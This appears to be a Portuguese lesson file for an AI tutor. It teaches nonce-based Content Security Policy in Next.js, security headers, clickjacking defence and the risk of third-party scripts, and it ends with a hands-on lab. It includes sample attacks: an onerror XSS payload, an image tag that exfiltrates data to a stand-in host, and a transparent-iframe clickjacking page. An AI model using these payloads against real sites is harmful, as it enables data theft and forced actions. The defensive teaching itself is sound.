---
name: aula-2-5
description: Aula 2.5, CSP, cabeçalhos e o código de terceiros na página. O aluno escreve uma CSP com nonce que funciona num app Next.js, configura os cabeçalhos de segurança e trata todo script de terceiro como código com acesso total à página. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 2.5: CSP, cabeçalhos e o código de terceiros na página

**Goal:** o aluno escreve uma CSP estrita com nonce (ou hash) que roda num app Next.js sem quebrar a página, passa por report-only antes de aplicar, sabe o que cada cabeçalho de segurança faz e onde configurá-lo, fecha o clickjacking com `frame-ancestors` e decide com critério que script de terceiro entra na página e como.

Contexto para discorrer, do seu jeito: na última aula ele corrigiu o XSS. Avance seis meses. Alguém pede uma tela nova, o agente escreve um `dangerouslySetInnerHTML` com o texto de um cliente e ninguém repara. O payload entra de novo. Existe alguma coisa que ainda segure?

Existe, e não mora no seu código: mora no navegador. Junto com cada página, o servidor pode mandar instruções em cabeçalhos: "só rode script que tenha esta senha", "nunca fale comigo sem HTTPS", "não deixe ninguém me pôr dentro de um iframe". O navegador obedece mesmo quando o HTML já foi adulterado. A aula passa por essas ordens, da mais forte (a CSP) às mais simples, e termina no caso em que nenhuma ajuda: o script que você mesmo convidou. Fica para depois: TLS por dentro (3.2), cadeia de dependências (8.3), vazamento por imagem do chatbot (9.2), borda e WAF (11.4).

## Antes de começar

- **Cabeçalho de resposta** (2.1): linhas de texto que o servidor manda antes do HTML. O usuário não vê; o navegador obedece.
- **O payload da 2.4:** `<img src=x onerror="...">` gravado num texto de usuário. Ele volta hoje.
- **Script inline e externo:** inline é o código escrito dentro do próprio HTML, entre `<script>` e `</script>` ou num atributo como `onerror=`. Externo é o que vem de um arquivo, por `<script src="...">`.
- **Página estática e dinâmica:** a estática é gerada uma vez, no build, e a mesma cópia serve a todos, guardada na CDN. A dinâmica é gerada a cada pedido.

Para o laboratório, confira se a correção da 2.4 está aplicada; quem pulou roda `./balcao aplicar 2.4`. Ela será desfeita de propósito e refeita no fim.

## Como explicar

São cinco marcos, e o primeiro é o mais longo. Se o tempo apertar, `clickjacking` cabe em cinco minutos, e os "Para ir mais fundo" só entram se ele perguntar.

### csp-nonce

**Comece por:** a pergunta de previsão do marco. O payload voltou a entrar no HTML; com a CSP ligada, ele executa?

**A ideia:** a **CSP** (*Content Security Policy*) é um cabeçalho em que o servidor diz ao navegador o que aquela página pode carregar e executar. Chegue à forma boa passando pelas duas ruins, porque são as que ele vai encontrar.

*Tentativa 1: "só aceito scripts destes endereços".* Parece óbvio, mas o Next.js, como quase todo framework, põe scripts inline na página, e script inline não tem endereço. A página quebra.

*Tentativa 2: então libero os inline, com `'unsafe-inline'`.* A página volta a funcionar. O `onerror` do atacante também, porque ele é inline. A política existe e não segura nada.

*O que resolve: uma senha que muda a cada resposta.* O servidor sorteia um valor, o **nonce**, escreve no cabeçalho e em cada `<script>` legítimo. O navegador só executa o que traz o valor certo. O atacante gravou o payload dele ontem, no banco; não tem como saber o número de hoje.

**Mostre:** a resposta como texto.

```http
Content-Security-Policy: script-src 'nonce-R4nd0m' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```
```html
<script nonce="R4nd0m" src="/app.js"></script>   ← executa: a senha bate
<script>roubar()</script>                        ← recusado: sem senha
<img src=x onerror="roubar()">                   ← a tag entra na página, o onerror é recusado
```

O terceiro é o da 2.4. Um atributo como `onerror` não tem onde levar nonce, então sob essa política nenhum executa. No console aparece: `Executing inline event handler violates the following Content Security Policy directive 'script-src ...'. [...] The action has been blocked.`

Agora as outras partes, uma frase cada:

| Diretiva | O que fecha |
|---|---|
| `'strict-dynamic'` | o script com senha pode carregar outros (um analytics que puxa um segundo arquivo); listas de endereço passam a ser ignoradas |
| `object-src 'none'` | `<object>` e `<embed>`, portas antigas de execução |
| `base-uri 'none'` | uma tag `<base>` injetada que mudaria o endereço dos scripts relativos |
| `img-src`, `connect-src` | para onde imagem e `fetch` podem ir: corta o `<img src="https://fora.example/?dado">` que o DOMPurify deixa passar |
| `form-action` | para onde um formulário pode enviar |

No Next.js 16, o nonce nasce no `proxy.ts`, o antigo `middleware.ts`:

```ts
import { NextResponse, type NextRequest } from 'next/server'

export function proxy(request: NextRequest) {
  const nonce = Buffer.from(crypto.randomUUID()).toString('base64')
  const csp = [
    "default-src 'self'",
    `script-src 'nonce-${nonce}' 'strict-dynamic'`,
    `style-src 'self' 'nonce-${nonce}'`,
    "img-src 'self' data:",
    "connect-src 'self'",            // some o endereço do Supabase e o do WebSocket, se usar
    "object-src 'none'",
    "base-uri 'none'",
    "form-action 'self'",
    "frame-ancestors 'none'",
  ].join('; ')

  const cabecalhos = new Headers(request.headers)
  cabecalhos.set('x-nonce', nonce)                  // para ler num componente seu
  cabecalhos.set('Content-Security-Policy', csp)    // o Next lê daqui e marca os scripts dele
  const resposta = NextResponse.next({ request: { headers: cabecalhos } })
  resposta.headers.set('Content-Security-Policy', csp)   // o navegador lê daqui
  return resposta
}
```

O `proxy.ts` sorteia a senha, mas quem a escreve nas tags é o Next, ao montar a página. Página **estática** foi montada no build, antes de existir pedido: sai sem nonce, e em produção o navegador recusa todos os scripts dela. Em desenvolvimento o defeito não aparece, porque ali a página é montada a cada pedido. Ou seja, a página **precisa** ser dinâmica, e o `proxy.ts` não faz isso sozinho. Ler o pedido faz, e ainda entrega o nonce para um script seu:

```tsx
// app/layout.tsx
import { headers } from 'next/headers'
import Script from 'next/script'

export default async function Layout({ children }: { children: React.ReactNode }) {
  const nonce = (await headers()).get('x-nonce') ?? undefined   // ler o pedido torna a página dinâmica
  return (
    <html lang="pt-BR">
      <body>
        {children}
        <Script src="https://analytics.example/a.js" nonce={nonce} />
      </body>
    </html>
  )
}
```

Se não há script seu para marcar, chamar `await connection()`, de `next/server`, na página tem o mesmo efeito. Confira na saída do `next build`: a rota tem de aparecer com `ƒ` (dinâmica), não com `○` (estática).

E o custo, dito de frente: página dinâmica é montada a cada visita. Saem a geração estática e o ISR, que regera a cópia estática de tempos em tempos. A CDN deixa de guardar o HTML. E o Partial Prerendering, que serve uma casca estática e completa o resto, é incompatível. Nonce fixo, gerado no build, não é atalho: qualquer visitante lê o valor na página e o copia. Para um painel logado, quase não muda. Para um site institucional, muda. Nele cabe a alternativa por **hash**, em que a política lista a impressão digital de cada script permitido.

**Onde confunde:** dois enganos. "CSP só barra script de fora": a estrita barra justamente o inline. E "com CSP, não preciso mais escapar": o HTML do atacante continua entrando. Ele não executa script, mas ainda pode pôr um link falso ou um texto enganoso. CSP é o cinto; o escape é o freio.

**Se ele travar:** uma fábrica em que todo pacote precisa da etiqueta do dia. O ladrão consegue pôr um pacote na esteira, mas a etiqueta foi sorteada hoje de manhã. Se a etiqueta fosse a mesma o ano todo, bastaria copiar.

**Para ir mais fundo:**
- Por que não lista de endereços: CDNs grandes hospedam bibliotecas antigas e respostas JSONP (2.3) que executam o que o atacante mandar. O CSP Evaluator marca `cdnjs.cloudflare.com` e `cdn.jsdelivr.net` em `script-src` como severidade alta por isso.
- Com nonce presente, o navegador ignora `'unsafe-inline'`. Há políticas que trazem os dois só para navegador antigo.
- `default-src` não cobre `base-uri`, `form-action` nem `frame-ancestors`: sem declarar, estão abertos.
- Copiar a doc do Next.js não é cumprir o padrão: o exemplo "sem nonce" usa `'unsafe-inline'` em `script-src`, e o com nonce usa `base-uri 'self'`. O ASVS 3.4.3 (nível 2) pede `object-src 'none'`, `base-uri 'none'` e nonce, hash ou lista; no nível 3, nonce ou hash por resposta.
- Hash no Next.js: existe por SRI, experimental. Em desenvolvimento, o React precisa de `'unsafe-eval'`; em produção, não.

### report-only

**Comece por:** "sua política está pronta. O que ela quebra no app?" Ninguém sabe de cabeça: há o mapa, a fonte, o widget de pagamento, o estilo da biblioteca de componentes.

**A ideia:** existe o mesmo cabeçalho em modo ensaio: `Content-Security-Policy-Report-Only`. O navegador avalia tudo, anota o que teria bloqueado e deixa passar. A receita: publicar em report-only, usar o app inteiro, ler as violações, ajustar, repetir até sobrar só o que é ataque ou lixo. Então trocar o nome do cabeçalho.

**Mostre:** uma violação e como se lê.

```
Loading the image 'https://fora.example/img?d=abc' violates the following Content Security
Policy directive: "img-src 'self' data:". The policy is report-only, so the violation has been
logged but no further action has been taken.

  o quê:      uma imagem de fora.example
  qual regra: img-src
  decisão:    é minha? ponho o endereço na regra. Não é? achei um problema.
```

O que costuma aparecer, e a resposta:

| Violação | O que fazer |
|---|---|
| script inline do próprio app | pôr o nonce na tag, como no `layout.tsx`; num `<script>` comum também é `nonce={nonce}` |
| script de analytics que roda, mas não consegue enviar os dados | somar o endereço dele em `connect-src` |
| foto vinda do storage | somar aquele endereço, e só ele, em `img-src` |
| chamada ao Supabase ou ao WebSocket | somar em `connect-src` |
| `<style>` posto por biblioteca de componentes | nonce, se ela aceitar; se não, a saída da linha de baixo |
| atributo `style="..."`, que o React escreve no HTML do servidor quando há `style={{...}}` | não aceita nonce. Ponha `'unsafe-inline'` em `style-src` **no lugar** do nonce: com os dois juntos, o navegador ignora o `'unsafe-inline'`. Só em `style-src`, com o motivo escrito |
| algo que você não reconhece | pode ser extensão do seu navegador: repita numa janela limpa |

**Onde confunde:** achar que report-only protege. No passo 3 do laboratório ele vê a violação no console e o dado roubado chegando à escuta, ao mesmo tempo. É medição, e medição que ninguém termina é o estado mais comum de CSP por aí.

**Se ele travar:** é o alarme novo da loja em modo teste. Ele apita no seu celular quando alguém entra, mas ainda não chama ninguém.

**Para ir mais fundo:** em produção, quem vê o console é o cliente. Para receber as violações, declare um destino: `Reporting-Endpoints: csp="https://..."` e, na política, `report-to csp`. A forma antiga, `report-uri`, está obsoleta, e o MDN sugere mandar as duas enquanto há navegador sem a nova. Dá para ter os dois cabeçalhos juntos: a política atual aplicada e a próxima em ensaio. Se só o atributo `style` incomoda, `style-src-attr 'unsafe-inline'` libera o atributo e deixa o nonce valendo para `<style>`. O ASVS 3.4.7 (nível 3) pede o destino de relatório.

### cabecalhos

**Comece por:** rode com ele `curl -sI` no site dele já publicado. "O que aqui foi você que escolheu?" Normalmente, nada.

**A ideia:** cada cabeçalho desliga um comportamento antigo do navegador que hoje ajuda o atacante. Não precisa decorar; precisa saber a pergunta de cada um.

| Pergunta | Cabeçalho | Sem ele |
|---|---|---|
| Pode falar comigo sem HTTPS? | `Strict-Transport-Security` (HSTS) | qualquer visita por `http://` viaja aberta a quem está na mesma rede |
| Pode adivinhar o tipo de um arquivo? | `X-Content-Type-Options: nosniff` | um `.txt` enviado por usuário, chamado por `<script src>`, executa |
| Quanto do endereço conto aos outros? | `Referrer-Policy` | caminho e query, às vezes com token, podem ir para terceiros |
| Que recursos do aparelho eu uso? | `Permissions-Policy` | um script injetado pode pedir câmera e localização em seu nome |
| Quem abriu minha janela mantém um fio comigo? | `Cross-Origin-Opener-Policy` (COOP) | a outra página guarda uma referência à sua e, com ela, pode trocar o endereço da sua aba por um login falso |

**Mostre:** os fixos moram no `next.config.ts`; só a CSP com nonce, que muda a cada resposta, precisa do `proxy.ts`. Fora do Next, na Vercel, vão no `vercel.json`.

```ts
import type { NextConfig } from 'next'

const nextConfig: NextConfig = {
  async headers() {
    return [{
      source: '/(.*)',
      headers: [
        // comece com max-age=300, sem includeSubDomains; leia os três degraus antes
        { key: 'Strict-Transport-Security', value: 'max-age=31536000; includeSubDomains' },
        { key: 'X-Content-Type-Options', value: 'nosniff' },
        { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' },
        { key: 'Permissions-Policy', value: 'camera=(), microphone=(), geolocation=()' },
        { key: 'Cross-Origin-Opener-Policy', value: 'same-origin' },
      ],
    }]
  },
}
export default nextConfig
```

Pare no HSTS, o único que pode derrubar coisa sua. Ele diz ao navegador: "pelos próximos `max-age` segundos, só HTTPS comigo". O navegador **guarda** a ordem. Três degraus, cada um mais difícil de desfazer:

1. Só o domínio: vale para quem já visitou uma vez.
2. `includeSubDomains`: vale também para todo subdomínio, inclusive os que você esqueceu e os internos. O que só fala HTTP para de abrir.
3. `preload`: o domínio entra numa lista que vem embutida no navegador. Vale até para quem nunca visitou, e sair leva meses.

**Onde confunde:** tratar `preload` como "a versão mais segura", que se liga por garantia. A própria página da lista hoje diz que HSTS é recomendado e que o preload **não** é, porque o ganho é pequeno e o erro custa caro. Se um dia fizer sentido, vem depois de um inventário de subdomínios.

**Se ele travar:** HSTS é um recado na geladeira de cada visitante: "na casa dele, só pela porta da frente". Trocar de ideia não adianta: o recado está na geladeira dos outros até vencer.

**Para ir mais fundo:**
- Suba o `max-age` em degraus: cinco minutos, uma semana, um mês, um ano. O ASVS 3.4.1 pede um ano (nível 1) e subdomínios (nível 2); o preload só aparece no nível 3 (3.7.4), na direção contrária do conselho da lista.
- A Vercel já manda HSTS de dois anos em domínio próprio, sem `includeSubDomains`. Confira com `curl` antes de somar.
- `nosniff` precisa do par: `Content-Type` certo e com charset (4.1.1). Os dois valem em toda resposta, inclusive na API.
- O padrão dos navegadores atuais já é `strict-origin-when-cross-origin`, que manda só a origem para fora; declarar evita depender do padrão.
- COOP `same-origin` pode quebrar login por popup; nesse caso, `same-origin-allow-popups`. COOP é nível 3 (3.4.8). COEP e CORP completam o isolamento entre origens e servem a recursos privados; raramente um app como o dele precisa.

### clickjacking

**Comece por:** "o atacante não consegue ler o seu painel nem rodar script nele. Mas consegue *mostrar* o seu painel, dentro da página dele. O que dá para fazer com isso?"

**A ideia:** um iframe coloca a sua página dentro de outra. Se ela for deixada transparente e posicionada em cima de um botão atraente, a vítima clica no que vê e acerta o que não vê. O clique é de verdade, na sua página de verdade, com a sessão dela. Isso é **clickjacking**, sequestro de clique.

**Mostre:**

```html
<!-- página do atacante -->
<style>
  iframe { position: absolute; top: 0; left: 0; width: 600px; height: 400px; opacity: 0.0001; z-index: 2 }
  button { position: absolute; top: 210px; left: 140px; z-index: 1 }
</style>
<button>Resgatar prêmio</button>
<iframe src="https://app.loja.com.br/conta/excluir"></iframe>   <!-- "Confirmar" fica sobre o botão -->
```

A defesa é dizer quem pode te embutir, na CSP: `frame-ancestors 'none'`, ou a lista exata de quem pode. O navegador se recusa a desenhar, e o console mostra `Framing '...' violates the following Content Security Policy directive: "frame-ancestors 'none'"`.

O parente menor, **tabnabbing**: uma página aberta por você trocava o endereço da aba de origem, por `window.opener`, e a vítima voltava para um login falso. Os navegadores atuais cortam esse fio em todo `target="_blank"`. Ele sobra no `window.open(url)` sem a opção `'noopener'`.

**Onde confunde:** pensar que a defesa de CSRF cobre isto. A requisição parte da *sua* página, com o `Origin` certo e o token certo. E `frame-src` não é `frame-ancestors`: o primeiro diz o que você pode embutir; o segundo, quem pode embutir você.

**Se ele travar:** um contrato embaixo de um papel-carbono. Você assina a lista de presença; a assinatura sai no contrato.

**Para ir mais fundo:** com `SameSite=Lax`, o cookie não vai para um iframe que está dentro de outro site, então a vítima aparece deslogada e o golpe murcha. Sobra quem usa `SameSite=None` e quem tem subdomínio irmão hostil (2.2). `X-Frame-Options` é o cabeçalho antigo: ainda funciona, mas o ASVS 3.4.6 (nível 2) o trata como obsoleto e pede `frame-ancestors` em toda resposta.

### terceiros

**Comece por:** "quantas pessoas conseguem mudar, agora, o código que roda na sua página?" Ele vai contar o time. Depois peça que conte os `<script src>` de fora: analytics, pixel, widget de chat.

**A ideia:** um `<script src="https://fornecedor...">` não roda na origem do fornecedor. Roda na **sua**. Para o navegador, é código seu: lê o que o usuário digita, lê o token do caminho A, muda a tela. É o mesmo poder do XSS, só que com convite. E a CSP não protege dele, porque foi você que o autorizou.

A pergunta útil deixa de ser "confio nesta empresa?" e passa a ser "sei exatamente que arquivo vai rodar?". Para isso existe o **SRI** (*Subresource Integrity*): você escreve na tag a impressão digital do arquivo, e o navegador só executa se o que baixou bater.

**Mostre:**

```html
<script src="https://cdn.exemplo.com/grafico@4.4.1/grafico.min.js"
        integrity="sha384-…"
        crossorigin="anonymous"></script>
```
```bash
# gerar a impressão digital do arquivo que você conferiu
curl -s https://cdn.exemplo.com/grafico@4.4.1/grafico.min.js | openssl dgst -sha384 -binary | openssl base64 -A
```

O comando imprime só a impressão digital; na tag, escreva `sha384-` na frente dela.

Se um byte mudar: `Failed to find a valid digest in the 'integrity' attribute [...] The resource has been blocked.`

SRI só serve para arquivo que não muda. Daí a decisão, em ordem:

1. **Precisa mesmo?** Boa parte sai aqui.
2. **O arquivo é fixo e versionado?** SRI, ou uma cópia hospedada por você.
3. **Muda quando o fornecedor quer?** Peça uma versão fixa, ou ponha o widget num iframe de outra origem, onde ele não lê a sua página. O endereço do iframe entra em `frame-src`; sem isso, o `default-src 'self'` o recusa.
4. **Nada disso dá?** Então você está aceitando um risco: escreva o motivo, quem é o dono e o que ele alcança, e não o carregue em tela sensível.

O registro é uma linha por script: `widget de chat · motivo: atendimento · dona: Ana · versão: do fornecedor, sem SRI · só na vitrine, nunca no painel`.

**Onde confunde:** "coloquei SRI, resolvido". Num script que o fornecedor atualiza toda semana, o SRI funciona perfeitamente: bloqueia na primeira atualização, e a sua página quebra. Ele detecta mudança; não distingue melhoria de ataque.

**Se ele travar:** dar a chave de casa a um entregador. Nonce é você abrindo a porta para ele. SRI é conferir se é a mesma pessoa de ontem. Se a empresa manda alguém diferente todo dia, conferir o rosto não ajuda.

**Para ir mais fundo:** `'strict-dynamic'` estende a confiança ao que o script convidado carregar depois, sem aviso. `connect-src` e `img-src` ainda limitam para onde ele manda dados. O `crossorigin` é necessário porque o navegador só confere o conteúdo de um arquivo de fora se puder lê-lo, e isso passa por CORS (2.3). O ASVS 3.6.1 pede recurso externo só estático, versionado e com SRI, ou a decisão documentada; é nível 3, e vale como hábito desde já.

## Marcos

`node .claude/scripts/trilha.js milestone 2.5 <id>`:

- `csp-nonce`: ele escreve a política estrita e sabe o que nonce, `strict-dynamic`, `object-src` e `base-uri` fazem, por que no Next.js a página com nonce precisa ser dinâmica e o que isso custa. *Previsão, antes:* com a CSP com nonce aplicada e a correção da 2.4 desfeita, o `<img src=x onerror=…>` volta a entrar no HTML; ele executa? Caça quem acha que CSP só bloqueia script externo, ou que substitui o escape.
- `report-only`: ele sabe medir com report-only, ler violação e só então aplicar.
- `cabecalhos`: ele sabe o que HSTS, `nosniff`, `Referrer-Policy`, `Permissions-Policy` e COOP fazem e onde se configuram. *Conceito:* um cliente quer HSTS com `includeSubDomains` e `preload` no domínio principal, e a intranet dele, num subdomínio, só fala HTTP; o que acontece? Caça quem liga preload sem inventário.
- `clickjacking`: ele fecha o embutimento com `frame-ancestors` e sabe que `_blank` já é `noopener`.
- `terceiros`: ele trata script de terceiro como código com acesso total e sabe quando SRI serve. *Aplicação:* o cliente quer o widget de chat de um fornecedor, servido de um CDN que troca o arquivo a cada versão; você põe SRI? Caça quem acha que SRI resolve script que muda.

## Caso real

polyfill.io, junho de 2024. Mais de 100 mil sites tinham na página uma linha apontando para `cdn.polyfill.io`, um serviço gratuito que fazia navegador antigo entender código novo. Em fevereiro, uma empresa comprou o domínio e a conta do projeto no GitHub. Nenhum dos sites mudou uma vírgula. Em junho, a Sansec mostrou que o script passara a redirecionar visitantes de celular para um site de apostas, só em certos aparelhos e horários, e ficava quieto quando percebia um administrador.

Conte no marco `terceiros`, depois da explicação do SRI, e pergunte: SRI teria evitado? Não ali: o arquivo era montado conforme os cabeçalhos de cada visita, então não havia impressão digital fixa para anotar. A Cloudflare passou a trocar as chamadas por uma cópia própria, e a Namecheap suspendeu o domínio. O autor original já recomendava remover: navegador moderno não precisa daquilo. É o degrau 1 da lista, "precisa mesmo?".

## Laboratório

**O que dá para fazer hoje.** A parte do Balcão ainda não foi publicada, e o kit não tem outro alvo para esta aula. Os quatro passos valem hoje num projeto Next.js vazio, como explica o último parágrafo desta seção. Quem não quer montar o projeto agora faz só o passo 4 e vê uma CSP ser contornada no lab gratuito [Reflected XSS protected by CSP, with CSP bypass](https://portswigger.net/web-security/cross-site-scripting/content-security-policy/lab-csp-bypass), da PortSwigger, que é difícil: vale ler a solução depois de tentar. Repetir no Balcão fica para depois, sem prejuízo da aula.

Na oficina, no navegador do Burp. É ★. Uns 60 minutos, fora da sala.

1. No Balcão, some ao `proxy.ts` a CSP estrita com nonce, como `Content-Security-Policy-Report-Only` (troque o nome nas duas linhas `set`). O arquivo já renova a sessão do Supabase: acrescente, não substitua. Como o Balcão roda em modo de desenvolvimento, `script-src` precisa também de `'unsafe-eval'`, e `style-src`, de `'unsafe-inline'` no lugar do nonce: é o que a doc do Next.js usa em desenvolvimento. Navegue por loja, painel e chatbot e anote as violações no console. *Esperado:* aparecem pelo menos as chamadas ao Supabase, e você soma os endereços em `connect-src`. *Se o login parar:* a sessão deixou de ser renovada; volte e veja se a resposta que leva os cookies é a mesma que leva a CSP. Ajuste até não haver violação legítima.
2. Troque para `Content-Security-Policy` e use o app de novo. *Esperado:* tudo funciona. *Se os botões não respondem:* os scripts do Next ficaram sem nonce; confira se a política foi posta também nos cabeçalhos do pedido. *Se eles só param depois de `next build` e `next start`, ou no site publicado:* a página é estática; procure o `○` na saída do build e torne-a dinâmica, como no `layout.tsx` da aula.
3. O mesmo payload nos dois modos. Desfaça a sua correção da 2.4, abra o `./balcao escuta` e, antes de cada rodada, preveja o que chega lá.
   - Volte o nome do cabeçalho para `Content-Security-Policy-Report-Only` e repita o payload armazenado. *Esperado:* o console acusa o `onerror`, dizendo que a política é report-only, **e** a escuta recebe o dado. *Se a escuta ficar quieta já aqui:* o payload não entrou na página; veja no DevTools se o `<img>` está no HTML, com o `onerror`.
   - Troque de novo para `Content-Security-Policy` e repita. *Esperado:* o `<img>` continua no HTML, o console mostra a recusa do `onerror` e a escuta não recebe nada.

   No fim, refaça a correção.
4. Cole a política, na versão de produção (sem essas duas exceções), no CSP Evaluator. *Esperado:* nenhum item de severidade alta. Para ver o contrário, cole uma com `'unsafe-inline'` e sem nonce. Depois rode o MDN HTTP Observatory num site dele já publicado e anote o que falta; ele não alcança a oficina.

Ele traz: a política, o que o console e a escuta mostraram em cada modo do passo 3, o resultado do Evaluator e a nota do Observatory. Passa se a página funciona com a CSP aplicada, o payload é bloqueado e o Evaluator não aponta bypass de severidade alta. `./balcao conferir 2.5` confirma de fora.

Sem o Balcão à mão, os quatro passos valem num projeto Next.js vazio dele, com o `proxy.ts` e o `layout.tsx` da aula (sem o `<Script>` de exemplo) e o payload num `dangerouslySetInnerHTML` renderizado no servidor. No lugar da escuta, use a aba Network: o pedido do payload aparece em report-only e não aparece com a política aplicada.

## Para fixar

No fim, ele deveria conseguir dizer, sem olhar:

- A CSP com nonce só executa o script que traz a senha daquela resposta; o `onerror` injetado não tem como trazer.
- Ela é a segunda linha: o escape da 2.4 continua obrigatório.
- Report-only mede, não protege. Primeiro meço, depois aplico.
- Script de terceiro roda como se fosse meu; SRI só serve se o arquivo não muda.
- No meu app, os scripts de fora são ___, e o que ficaria sem motivo escrito é ___.

Onde isso entra: `curl -sI` no site publicado dele, e uma lista dos cabeçalhos que faltam e dos scripts de terceiros, com motivo e dono.

Próxima: Q2, Quiz do Módulo 2. Gancho: as cinco aulas misturadas em cenários.
